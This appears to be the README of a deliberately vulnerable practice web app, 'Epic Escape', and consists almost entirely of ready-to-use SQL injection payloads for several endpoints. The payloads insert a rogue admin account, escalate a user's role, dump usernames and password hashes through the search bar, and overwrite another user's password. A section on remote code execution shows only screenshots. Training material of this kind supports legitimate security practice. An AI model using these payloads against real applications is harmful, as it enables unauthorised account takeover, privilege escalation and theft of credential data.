# Epic Escape Web App 
![localImage](./assets/images/logo.png)

## SQLi Exploits
### Add Packages SQLi
**Endpoint: /packages/create**
```
Name', 'Malious Description', 500.00, 'image.jpg'); INSERT INTO users (username, password_hash, email, role) VALUES ('evil', 'ZXZpbHVzZXI=', 'evil@evil.com', 'admin'); --

Name', 'Malious Description', 500.00, 'image.jpg'); UPDATE users SET role = 'admin' WHERE user_id = 2; --
```

### Add Destination SQLi
**Endpoint: /destinations/create**
```
Name', 'Malious Description', 'image.jpg'); INSERT INTO users (username, password_hash, email, role) VALUES ('evil', 'ZXZpbHVzZXI=', 'evil@evil.com', 'admin'); --

Name', 'Malious Description', 'image.jpg'); UPDATE users SET role = 'admin' WHERE user_id = 2; --
```

### Search Bar SQLi 
**Endpoint: /search**
```
' UNION SELECT 1, username, password_hash FROM users--
' UNION SELECT 1,username, password_hash FROM users WHERE role = 'admin'--
```

### Contact Us SQLi
**Endpoint: /contact_us**

`'); UPDATE users SET password_hash = 'aGFja2VkCg==' where user_id = 1;--`


![localImage](./assets/images/contact_us_epic_escape.png)

## RCE Exploits

### Admin Sys Mon
**Endpoint: /admin/sys_mon**

![localImage](./assets/images/sys_mon_rce.png)

